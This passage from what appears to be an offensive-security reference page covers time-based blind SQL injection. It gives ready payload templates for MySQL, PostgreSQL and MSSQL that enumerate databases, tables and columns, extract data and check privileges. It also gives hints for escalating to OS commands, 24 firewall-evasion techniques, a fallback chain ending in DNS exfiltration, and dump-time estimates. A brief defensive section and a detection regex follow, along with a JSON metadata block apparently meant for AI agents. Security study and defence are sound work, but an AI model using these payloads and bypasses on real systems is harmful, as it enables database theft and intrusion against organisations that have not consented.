-- MySQL
IF(ASCII(SUBSTRING(DATABASE(),{pos},1))>{mid}, SLEEP(5), 0)

-- PostgreSQL
CASE WHEN ASCII(SUBSTRING(current_database(),{pos},1))>{mid} THEN pg_sleep(5) ELSE pg_sleep(0) END

-- MSSQL
IF ASCII(SUBSTRING(DB_NAME(),{pos},1))>{mid} WAITFOR DELAY '0:0:5'
```

### Step 6: Enumerate Table Names

```sql
-- MySQL
IF(ASCII(SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT {n},1),{pos},1))>{mid}, SLEEP(5), 0)

-- PostgreSQL
CASE WHEN ASCII(SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 1 OFFSET {n}),{pos},1))>{mid} THEN pg_sleep(5) ELSE pg_sleep(0) END

-- MSSQL
IF ASCII(SUBSTRING((SELECT TOP 1 name FROM sysobjects WHERE xtype='U'),{pos},1))>{mid} WAITFOR DELAY '0:0:5'
```

### Step 7: Enumerate Column Names

```sql
-- MySQL
IF(ASCII(SUBSTRING((SELECT column_name FROM information_schema.columns WHERE table_name='{table}' LIMIT {n},1),{pos},1))>{mid}, SLEEP(5), 0)
```

### Step 8: Extract Data Values

```sql
-- MySQL
IF(ASCII(SUBSTRING((SELECT {column} FROM {table} LIMIT {row},1),{pos},1))>{mid}, SLEEP(5), 0)
```

### Step 9: Check Privileges

```sql
-- MySQL FILE_PRIV
IF(MID((SELECT file_priv FROM mysql.user WHERE user='root'),1,1)='Y', SLEEP(5), 0)

-- MSSQL sysadmin role
IF (SELECT IS_SRVROLEMEMBER('sysadmin'))=1 WAITFOR DELAY '0:0:5'
```

### Step 10: Escalate (if applicable)

If database user has elevated privileges:
- **MSSQL:** Enable `xp_cmdshell` for OS command execution
- **PostgreSQL:** Use `COPY TO PROGRAM` for OS commands
- **MySQL:** Use `INTO OUTFILE` for file writes
- **Oracle:** Use `UTL_FILE` or `Java` stored procedures

---

## Post-Exploitation

### Extraction Optimization

- **Binary search:** 7 requests per character vs 96 for linear search
- **Bitwise extraction:** 7 independent requests per character, parallelizable
- **Character-set detection:** If data is known to be hex (passwords), narrow search space from 128 to 16 values (~4 requests per character)
- **Hakuin ML optimization:** 3-26x fewer requests than standard binary search

### Parallel Extraction

- **Position-level:** Extract positions 1, 2, 3, ... N simultaneously on separate connections
- **Bit-level:** Extract all 7 bits of a character in one round (7 parallel requests)
- **HTTP/2 multiplexed batch:** Pack 50-100 probes into a single HTTP/2 connection

### Full Database Dump Timing Estimates

| Target | Characters | Binary Search (5s) | Binary Search (2s) | Hakuin (2s) |
|--------|-----------|-------------------|-------------------|-------------|
| 20-char password | 140 requests | ~12 min | ~5 min | ~1 min |
| 10 table names (avg 12 chars) | 840 requests | ~70 min | ~28 min | ~8 min |
| 100 rows x 3 cols x 20 chars | 42,000 requests | ~58 hours | ~23 hours | ~7 hours |
| Full schema + 1000 rows | ~200,000 requests | ~12 days | ~5 days | ~1.5 days |

---

## Detection Evasion

### 24 WAF Bypass Techniques for Time Functions

1. **BENCHMARK substitution** -- Replace `SLEEP()` with `BENCHMARK(10000000, MD5('x'))` (MySQL)
2. **MySQL version comments** -- `/*!50000SLEEP*/(5)` executes only on MySQL >= 5.0
3. **CASE WHEN instead of IF** -- Universal SQL, avoids `IF(` pattern matching
4. **Inline comment injection** -- `SL/**/EEP(5)` breaks regex keyword detection
5. **Hex encoding** -- Build `SLEEP(5)` from hex via `PREPARE/EXECUTE`
6. **Variable-based delay** -- `SET @d=5; SELECT SLEEP(@d)` hides delay value
7. **Stacked WAITFOR** -- Separate delay into second statement (MSSQL)
8. **pg_sleep alternatives** -- `pg_sleep_for('5 seconds')` or `GENERATE_SERIES` (PostgreSQL)
9. **DNS-based timing (OAST)** -- Out-of-band DNS resolution as timing channel
10. **CPU-intensive operations** -- SHA2/MD5 chain, string repetition, mathematical chains
11. **GET_LOCK / IS_FREE_LOCK** -- Named lock blocking (MySQL, rarely filtered)
12. **ELT / FIELD / MAKE_SET** -- Alternative conditional functions (MySQL)
13. **JSON-based bypass** -- `JSON_EXTRACT` tautology + delay (Claroty Team82, 2022)
14. **Unicode normalization** -- Homoglyph apostrophes (U+02BC) normalized to ASCII
15. **Scientific notation** -- `1e0AND SLEEP(5)` as whitespace alternative (MySQL)
16. **HTTP Parameter Pollution** -- Split payload across duplicate parameters
17. **Chunked Transfer Encoding** -- Split payload across HTTP chunks
18. **Double URL encoding** -- `%2553LEEP(5)` bypasses single-decode WAFs
19. **HTTP/2 pseudo-header injection** -- Null byte or encoding in `:path`
20. **PREPARE/EXECUTE from hex** -- Build function name dynamically at runtime
21. **HANDLER statement** -- MySQL-specific direct table access (rarely inspected)
22. **Encoding chains** -- `SLEEP(CAST(X'35' AS UNSIGNED))` hides delay argument
23. **Whitespace alternatives** -- `%09` (tab), `%0a` (newline), `%a0` (NBSP), `()` as separator
24. **Nested/multiline comments** -- `'OR/* long benign comment */SLEEP(5)-- -`

---

## Variations & Edge Cases

### Fallback Chain: When Delay Functions Are Blocked

```
1. SLEEP() blocked?
   -> Try BENCHMARK(10000000, SHA1('x'))
2. BENCHMARK() also blocked?
   -> Try GET_LOCK('lock', 5) (requires concurrent session)
3. GET_LOCK() unavailable?
   -> Try heavy query: (SELECT COUNT(*) FROM info_schema.columns A, info_schema.columns B, info_schema.columns C)
4. Heavy query filtered?
   -> Try recursive CTE: WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r WHERE n < 5000000)
5. All blocked?
   -> Switch to out-of-band (DNS exfiltration via LOAD_FILE UNC path on Windows)
```

### Oracle: No Stacked Queries

Oracle does NOT support stacked queries in standard SQL injection contexts. This means `DBMS_LOCK.SLEEP()` and `DBMS_SESSION.SLEEP()` (which require PL/SQL blocks) cannot be injected in most scenarios. `DBMS_PIPE.RECEIVE_MESSAGE()` is the primary usable function because it works as an expression in a single SQL statement. When `DBMS_PIPE` is unavailable (privileges), heavy queries via `CONNECT BY` or Cartesian products on `all_objects` are the ONLY option.

### SQLite: No Native Delay

SQLite has no `SLEEP()` function. All delays use computationally expensive operations. `RANDOMBLOB(N)` combined with `HEX()`, `UPPER()`, and `LIKE()` is the standard technique. `RANDOMBLOB(500000000/2)` generates 250MB of random data, `HEX()` doubles it to ~500MB of hex string, `UPPER()` processes the entire string, and `LIKE()` performs pattern matching on this massive string. The combined CPU and memory load creates a 3-10 second delay depending on hardware. Use `--time-sec=10` with sqlmap for SQLite targets.

### Async/Queued Processing

Some modern architectures process database queries asynchronously. The HTTP response returns immediately (200 OK within milliseconds), and the actual database query runs in a background worker. In this case, the injected `SLEEP()` executes in the background but the attacker sees no delay in the HTTP response. Time-based blind injection is **impossible** against these endpoints. Switch to out-of-band (DNS/HTTP exfiltration) or boolean-based techniques.

### CDN/Load Balancer Timing Interference

CDNs and load balancers add unpredictable latency layers. Requests may be routed to different backend servers with different response times. Mitigation:
- Use cache-buster parameters to ensure each request reaches the origin
- Increase delay to overcome CDN-added variance
- Use `X-Cache-Status` header to verify cache misses
- If CDN caching is aggressive, inject unique comments or tautologies per request

### Connection Pooling Effects

Connection pools reuse database connections. The first request in a new connection may be slower (connection setup), and subsequent requests faster. This creates a "warm-up" period that can produce false positives. Mitigation:
- Send 3-5 warm-up requests before extraction begins
- Use persistent HTTP connections (keep-alive or HTTP/2)
- Recalibrate baseline periodically during long extraction sessions

### Backend Query Amplification

Some backends execute the injected query multiple times internally. CVE-2025-32993 (Vision Helpdesk) demonstrated that a `SLEEP(6)` payload produced a ~12-second response -- the backend executed the query twice. This means the observed delay may be 2x or more of the injected delay. Always use conditional TRUE/FALSE comparison rather than fixed thresholds.

---

## Modern Stack Specifics

### Serverless Cold Starts

AWS Lambda, Azure Functions, and GCP Cloud Functions exhibit "cold start" latency when a function instance has not been invoked recently. A cold start can add 1-10 seconds to response time, creating massive false positives for time-based injection. Mitigation:
- Send 5-10 warm-up requests before testing (force a warm start)
- Recalibrate baseline frequently (Lambda recycles instances)
- Use longer delays (10+ seconds) to differentiate from cold start latency
- Compare TRUE vs FALSE conditions rather than absolute timing

### Connection Pooling in Modern Frameworks

ORMs like SQLAlchemy, Hibernate, and ActiveRecord use connection pooling. Pool exhaustion can cause queued requests to wait for an available connection, adding seconds of latency unrelated to injection. Mitigation:
- Test during low-traffic periods
- Use single-threaded extraction (1 request at a time)
- Monitor connection pool metrics if possible

### Async Frameworks (Node.js, FastAPI, Go)

Async web frameworks (Express.js with async/await, FastAPI, Go goroutines) may not block the event loop while waiting for a database query. The `SLEEP()` executes on the database side, and the async framework awaits the result. Time-based injection still works here because the HTTP response is held until the database query completes. However, if the framework uses query timeouts (e.g., `statement_timeout` in PostgreSQL), the query may be killed before the delay completes. Calibrate delay below the query timeout.

### Microservice Architectures

In microservice architectures, the injectable parameter may pass through multiple services before reaching the database. Each hop adds latency and variance. The effective delay is the injected delay plus N hops of inter-service communication. Baseline measurement is critical to account for this overhead.

### GraphQL and Batched Queries

GraphQL resolvers may execute multiple database queries per request. If the injection is in one resolver, the delay only affects that resolver's query, but the total response time includes all resolvers. The effective signal may be diluted. Use longer delays to overcome the noise from parallel resolver execution.

---

## Real-World Examples

### 10 Non-WordPress Enterprise CVEs

> **Cross-reference note:** CVE-2023-48788 (FortiClientEMS) and CVE-2023-34362 (MOVEit Transfer) also appear on the [Error-Based SQL Injection](02-Error-Based.md) and [Classic In-Band SQL Injection](01-Classic-In-Band.md) pages respectively. Both vulnerabilities support multiple exploitation techniques. The entries here document their **time-based blind** exploitation specifically -- WAITFOR DELAY confirmation and timing-based extraction chains.

| CVE | Product | CVSS | Auth | DB | Time-Based Technique |
|-----|---------|------|------|----|--------------------|
| CVE-2024-43468 | Microsoft SCCM | 9.8 | None | MSSQL | WAITFOR DELAY in MP_Location service; xp_cmdshell to RCE as sysadmin |
| CVE-2024-22120 | Zabbix Server | 9.1 | Low | PostgreSQL | pg_sleep in unsanitized `clientip` audit log field; full DB dump -> admin -> RCE |
| CVE-2024-8924 | ServiceNow Now Platform | 7.5 | None | Proprietary | Blind SQLi with time-based + boolean inference; credential extraction from ITSM |
| CVE-2023-48788 | Fortinet FortiClientEMS | 9.8 | None | MSSQL | WAITFOR DELAY '00:00:10' confirmed by Horizon3.ai; binary protocol on port 8013 |
| CVE-2025-25257 | Fortinet FortiWeb | 9.8 | None | MySQL | SQLi in Authorization Bearer header; a WAF product vulnerable to SQL injection |
| CVE-2023-45684 | CFEngine Enterprise | 7.5 | None | PostgreSQL | PG_SLEEP in Mission Portal login page; credential extraction from IT management |
| CVE-2025-24799 | GLPI ITSM | 9.8 | None | MySQL | Time-based blind via `deviceid` in inventory endpoint; admin credential extraction |
| CVE-2024-32461 | LibreNMS | 8.8 | Low | MySQL | SLEEP in `package` parameter search; password hash extraction from monitoring |
| CVE-2025-32993 | Vision Helpdesk | Pending | None | MySQL | SLEEP(6) in Forgot Password `vis_username`; ~12s response (backend amplification) |
| CVE-2023-34362 | MOVEit Transfer (Cl0p) | 9.8 | None | MSSQL | Zero-day mass exploitation; 2,500+ orgs, 94M records, $15B damages |

### Key Patterns Across CVEs

1. **8/10 CVEs require no authentication.** Time-based blind SQLi overwhelmingly appears on unauthenticated attack surfaces.
2. **Enterprise infrastructure is the primary target class.** SCCM, Zabbix, ServiceNow, FortiWeb, CFEngine -- management planes of enterprise networks.
3. **SQL injection in non-web protocols.** CVE-2023-48788 was in a binary C++/Golang protocol on port 8013. CVE-2024-22120 was in audit log processing, not user-facing input.
4. **WAF products are not immune.** CVE-2025-25257: FortiWeb, a WAF appliance, had pre-auth SQLi in its own authentication code.
5. **Time-based blind is the gateway to RCE.** In 5/10 CVEs, SQLi was chained to OS command execution via xp_cmdshell, file writes, or privilege escalation.

### 6 Bug Bounty & Technical Writeups

1. **Horizon3.ai -- FortiClientEMS Deep Dive (CVE-2023-48788):** Reverse-engineered binary protocol, injected `WAITFOR DELAY` via FCTUID parameter, bypassed query uppercasing with MSSQL `CONVERT()` on hex-encoded payloads. RCE as NT AUTHORITY\SYSTEM. [Link](https://horizon3.ai/attack-research/attack-blogs/cve-2023-48788-fortinet-forticlientems-sql-injection-deep-dive/)

2. **WatchTowr Labs -- FortiWeb Pre-Auth SQLi to RCE (CVE-2025-25257):** Injected via Authorization Bearer header in Fabric Connector. MySQL `INTO OUTFILE` wrote Python .pth file to site-packages, executing as root. A WAF compromised through the vulnerability it prevents. [Link](https://labs.watchtowr.com/pre-auth-sql-injection-to-rce-fortinet-fortiweb-fabric-connector-cve-2025-25257/)

3. **Marx Chryz Del Mundo -- First Critical Bug ($3,500):** Time-based blind SQLi in ORDER BY clause. `(select*from(select(sleep(10)))a)` bypassed ORDER BY restrictions. MySQL 5.7.31 fingerprinted via version comments. [Link](https://marxchryz.medium.com/my-bug-bounty-journey-and-my-first-critical-bug-time-based-blind-sql-injection-aa91d8276e41)

4. **Nav1n0x -- Vision Helpdesk (CVE-2025-32993):** Unauthenticated SQLi in Forgot Password. `SLEEP(6)` produced 12-second response (backend amplification). Vendor non-responsive, all versions remain unpatched. [Link](https://nav1n.medium.com/sql-injection-in-vision-helpdesk-tools-a83dfc27f3ab)

5. **Priyanshu Shakya -- Super Blind SQLi ($20,000):** When time-based payloads fail, use OAST (out-of-band). Applications save parameters to analytics databases, triggering delayed DNS interactions from backend processing. [Link](https://medium.com/@pranshux0x/super-blind-sql-injection-20000-bounty-thousands-of-targets-still-vulnerable-f9b013765448)

6. **HackerOne #2759243 -- U.S. Department of Defense:** WAITFOR DELAY injection confirmed blind SQLi on government infrastructure. October 2024 via VDP. [Link](https://hackerone.com/reports/2759243)

### 3 Conference Talks

1. **James Kettle -- "Listen to the Whispers: Web Timing Attacks That Actually Work" (Black Hat USA 2024, DEF CON 32):** 200-microsecond detection via HTTP/2 single-packet attack. Bottom-quartile comparison of 30 measurements. Tested against 30,000 websites. Detected fully blind SQLi via `'` vs `''` sub-millisecond differentials. [Slides](https://i.blackhat.com/BH-US-24/Presentations/US-24-Kettle-Listen-to-the-whispers-web-timing-attacks-that-actually-work.pdf) | [Paper](https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work)

2. **Pruzinec & Nguyen -- "Hakuin: Injecting Brains Into Blind SQL Injection" (HITBSecConf 2023, HITB inCyber 2024):** 6x faster schema extraction, 26x faster on constrained columns via probabilistic language models. IEEE SPW 2023 published. [GitHub](https://github.com/pruzko/hakuin)

3. **David Caissy -- "Advanced Blind SQL Injection" (DEF CON 24 Workshop):** Binary search optimization, database-specific timing functions, practical extraction methodologies. [Materials](https://media.defcon.org/DEF%20CON%2024/DEF%20CON%2024%20workshops/DEF%20CON%2024%20-%20Workshop-David-Caissy-Advanced-Blind-SQL-Injection.pdf)

### 2 Real-World Breaches

1. **MOVEit Transfer Mass Exploitation (CVE-2023-34362, May-June 2023):** Cl0p ransomware gang exploited unauthenticated SQLi as zero-day. Deployed LEMURLOOT web shell for persistence. 2,500+ organizations compromised, 94+ million records exposed, $15+ billion estimated damages. Notable victims: US DOE, Johns Hopkins, BBC, British Airways, Shell, Ernst & Young. 10-day active exploitation window before widespread patching. Largest single SQL injection breach campaign in history.

2. **ResumeLooters Campaign (Nov-Dec 2023):** Automated SQL injection (sqlmap) and XSS against 65 job recruitment and retail websites. 2,079,027 unique email addresses plus PII stolen. Asia-Pacific focus (India, Taiwan, Thailand, Vietnam). Data sold via Telegram. Demonstrates SQLi remains the bread-and-butter attack for mass data theft using freely available tools.

---

## Skill Progression Path

| Level | Skill | Key Activity | Time Estimate |
|-------|-------|-------------|---------------|
| 0 | Conceptual | Understand timing as information channel | 2 hours |
| 1 | Basic Confirmation | Inject unconditional SLEEP, observe delay | 1 day |
| 2 | Manual Extraction | Extract data via conditional delay + binary search | 1 week |
| 3 | Tool Automation | Use sqlmap `--technique=T` for full dumps | 2 weeks |
| 4 | Heavy Queries | Exploit targets where SLEEP is blocked | 1 month |
| 5 | WAF Bypass | Apply 24 evasion techniques against real WAFs | 2 months |
| 6 | Advanced Timing | HTTP/2 single-packet, Timeless Timing, Hakuin | 3+ months |
| 7 | Custom Tooling | Build adaptive TimingOracle with statistical analysis | Ongoing |

**Recommended practice path:**
1. PortSwigger Lab: "Blind SQL injection with time delays" (unconditional delay)
2. PortSwigger Lab: "Blind SQL injection with time delays and information retrieval" (full extraction)
3. sqlmap `--technique=T` against deliberately vulnerable apps (DVWA, SQLi-labs)
4. Write a custom Python extraction script using the TimingOracle class
5. Practice heavy query techniques against SQLite targets (no native SLEEP)
6. Study Kettle's "Listen to the Whispers" paper and practice with Turbo Intruder

---

## Defensive Countermeasures

### Primary Defense: Parameterized Queries

The only complete prevention. Separates SQL structure from data values at the database driver level.

```python
# VULNERABLE
query = f"SELECT * FROM users WHERE id = '{user_input}'"

# SECURE (parameterized)
query = "SELECT * FROM users WHERE id = %s"
cursor.execute(query, (user_input,))
```

### Secondary Defenses

| Defense | Effectiveness | Limitation |
|---------|--------------|-----------|
| Parameterized queries | Complete | Must cover ALL queries |
| Input validation (strict allowlist) | High | Cannot allowlist all legitimate inputs |
| WAF rules (SLEEP, WAITFOR, pg_sleep) | Medium | Bypassed by 24+ evasion techniques |
| Query execution time limits | Medium | May break legitimate slow queries |
| Rate limiting | Medium | Slows but does not prevent extraction |
| Least-privilege DB accounts | Medium | Limits post-exploitation, not injection |
| Connection pool timeouts | Low | Adds noise but does not prevent |
| Error suppression | None | Time-based requires no errors |

### Detection Signatures

**Behavioral detection:**
- Monitor for anomalous latency patterns per endpoint
- Flag responses exceeding 5x baseline: `if response_time > baseline * 5`
- Detect repeated requests to same endpoint with minor parameter variations and consistent delay intervals

**Payload pattern detection (regex):**
```regex
(?i)(sleep\s*\(|pg_sleep\s*\(|waitfor\s+delay|benchmark\s*\(|dbms_pipe\.receive_message|randomblob\s*\()
```

**Fixed-value clustering:**
Attackers use round delay values (1s, 3s, 5s, 10s). Response times clustered around these exact values indicate injection probing. Normal traffic shows continuous, varied distribution.

---

## References

### Standards & Taxonomies
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CAPEC-7: Blind SQL Injection](https://capec.mitre.org/data/definitions/7.html)
- [OWASP A05:2025 Injection](https://owasp.org/Top10/A03_2021-Injection/)

### PortSwigger
- [Blind SQL Injection](https://portswigger.net/web-security/sql-injection/blind)
- [SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [Lab: Blind SQLi with Time Delays](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays)
- [Lab: Blind SQLi with Time Delays and Information Retrieval](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)
- [Listen to the Whispers: Web Timing Attacks That Actually Work](https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work)
- [The Single-Packet Attack](https://portswigger.net/research/the-single-packet-attack-making-remote-race-conditions-local)

### OWASP Testing Guides
- [WSTG: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [WSTG: Testing for SQL Server](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.3-Testing_for_SQL_Server)
- [WSTG: Testing for MySQL](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.2-Testing_for_MySQL)

### Research Papers & Talks
- [Kettle -- Listen to the Whispers (Black Hat USA 2024 Slides)](https://i.blackhat.com/BH-US-24/Presentations/US-24-Kettle-Listen-to-the-whispers-web-timing-attacks-that-actually-work.pdf)
- [Van Goethem et al. -- Timeless Timing Attacks (USENIX Security 2020)](https://www.usenix.org/conference/usenixsecurity20/presentation/van-goethem)
- [Pruzinec & Nguyen -- Hakuin: Optimizing Blind SQLi (IEEE SPW 2023)](https://ieeexplore.ieee.org/document/10188624/)
- [Caissy -- Advanced Blind SQL Injection (DEF CON 24)](https://media.defcon.org/DEF%20CON%2024/DEF%20CON%2024%20workshops/DEF%20CON%2024%20-%20Workshop-David-Caissy-Advanced-Blind-SQL-Injection.pdf)
- [Alonso & Parada -- Heavy Queries (DEF CON 16)](https://www.defcon.org/images/defcon-16/dc16-presentations/alonso-parada/defcon-16-alonso-parada-wp.pdf)
- [Claroty Team82 -- JSON-Based WAF Bypass (2022)](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf)

### Payload Repositories
- [PayloadsAllTheThings -- MySQL](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MySQL%20Injection.md)
- [PayloadsAllTheThings -- PostgreSQL](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md)
- [PayloadsAllTheThings -- MSSQL](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MSSQL%20Injection.md)
- [PayloadsAllTheThings -- Oracle](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/OracleSQL%20Injection.md)
- [PayloadsAllTheThings -- SQLite](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/SQLite%20Injection.md)
- [Advanced SQL Injection Cheatsheet (kleiton0x00)](https://github.com/kleiton0x00/Advanced-SQL-Injection-Cheatsheet)

### Tools
- [sqlmap](https://github.com/sqlmapproject/sqlmap) -- `--technique=T` for time-based
- [Hakuin](https://github.com/pruzko/hakuin) -- ML-optimized blind extraction
- [Turbo Intruder](https://github.com/PortSwigger/turbo-intruder) -- HTTP/2 timing attacks
- [Ghauri](https://github.com/r0oth3x49/ghauri) -- WAF bypass specialist

### CVEs
- [CVE-2024-43468 -- Microsoft SCCM (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2024-43468)
- [CVE-2024-22120 -- Zabbix Server (CVSS 9.1)](https://nvd.nist.gov/vuln/detail/CVE-2024-22120)
- [CVE-2024-8924 -- ServiceNow (CVSS 7.5)](https://nvd.nist.gov/vuln/detail/CVE-2024-8924)
- [CVE-2023-48788 -- FortiClientEMS (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2023-48788)
- [CVE-2025-25257 -- FortiWeb (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-25257)
- [CVE-2023-45684 -- CFEngine Enterprise (CVSS 7.5)](https://nvd.nist.gov/vuln/detail/CVE-2023-45684)
- [CVE-2025-24799 -- GLPI ITSM (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-24799)
- [CVE-2024-32461 -- LibreNMS (CVSS 8.8)](https://nvd.nist.gov/vuln/detail/CVE-2024-32461)
- [CVE-2025-32993 -- Vision Helpdesk (Pending)](https://nvd.nist.gov/vuln/detail/CVE-2025-32993)
- [CVE-2023-34362 -- MOVEit Transfer (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2023-34362)

### Bug Bounty Writeups
- [Horizon3.ai -- FortiClientEMS Deep Dive](https://horizon3.ai/attack-research/attack-blogs/cve-2023-48788-fortinet-forticlientems-sql-injection-deep-dive/)
- [WatchTowr -- FortiWeb Pre-Auth SQLi to RCE](https://labs.watchtowr.com/pre-auth-sql-injection-to-rce-fortinet-fortiweb-fabric-connector-cve-2025-25257/)
- [Marx Chryz -- Time-Based Blind SQLi ($3,500)](https://marxchryz.medium.com/my-bug-bounty-journey-and-my-first-critical-bug-time-based-blind-sql-injection-aa91d8276e41)
- [Nav1n0x -- Vision Helpdesk SQLi](https://nav1n.medium.com/sql-injection-in-vision-helpdesk-tools-a83dfc27f3ab)
- [Priyanshu Shakya -- Super Blind SQLi ($20,000)](https://medium.com/@pranshux0x/super-blind-sql-injection-20000-bounty-thousands-of-targets-still-vulnerable-f9b013765448)
- [HackerOne #2759243 -- U.S. DoD](https://hackerone.com/reports/2759243)

---

## AI Agent Metadata

```json
{
  "id": "WEB-CAT01-SQLi-TimeBasedBlind",
  "title": "Time-Based Blind SQL Injection",
  "category": "CAT-01-Injection-Attacks",
  "subcategory": "SQL Injection",
  "variant": "Time-Based Blind",
  "severity": "CRITICAL",
  "cvss_base": 9.8,
  "cwe": ["CWE-89"],
  "capec": ["CAPEC-7"],
  "owasp": "A05:2025",
  "mitre_attack": ["T1190", "T1005", "T1552.001", "T1059"],
  "affected_databases": ["MySQL", "MariaDB", "PostgreSQL", "MSSQL", "Oracle", "SQLite"],
  "delay_functions": {
    "mysql": ["SLEEP()", "BENCHMARK()", "GET_LOCK()"],
    "postgresql": ["pg_sleep()", "pg_sleep_for()", "GENERATE_SERIES()"],
    "mssql": ["WAITFOR DELAY", "WAITFOR TIME"],
    "oracle": ["DBMS_PIPE.RECEIVE_MESSAGE()", "DBMS_LOCK.SLEEP()", "DBMS_SESSION.SLEEP()"],
    "sqlite": ["RANDOMBLOB()+HEX()+UPPER()+LIKE()"]
  },
  "tools": ["sqlmap", "Hakuin", "Turbo Intruder", "Ghauri", "Burp Suite"],
  "cves_documented": [
    "CVE-2024-43468", "CVE-2024-22120", "CVE-2024-8924",
    "CVE-2023-48788", "CVE-2025-25257", "CVE-2023-45684",
    "CVE-2025-24799", "CVE-2024-32461", "CVE-2025-32993",
    "CVE-2023-34362"
  ],
  "payload_count": 99,
  "waf_bypass_techniques": 24,
  "key_research": [
    "Kettle 2024 -- HTTP/2 Single-Packet Timing (200us detection)",
    "Van Goethem 2020 -- Timeless Timing Attacks (100ns detection)",
    "Pruzinec 2023 -- Hakuin ML-Optimized Extraction (3-26x speedup)",
    "Alonso DEF CON 16 -- Heavy Query Technique"
  ],
  "extraction_speed": {
    "linear_worst": "96 queries/char",
    "binary_search": "7 queries/char",
    "hakuin_optimized": "2-4 queries/char (average)"
  },
  "prerequisites": "User-controllable input in SQL query, no parameterization",
  "signal": "Response time only (no content, no errors, no visible output)",
  "related_pages": [
    "01-Classic-In-Band.md",
    "02-Error-Based.md",
    "03-Union-Based.md",
    "04-Boolean-Based-Blind.md"
  ]
}
```
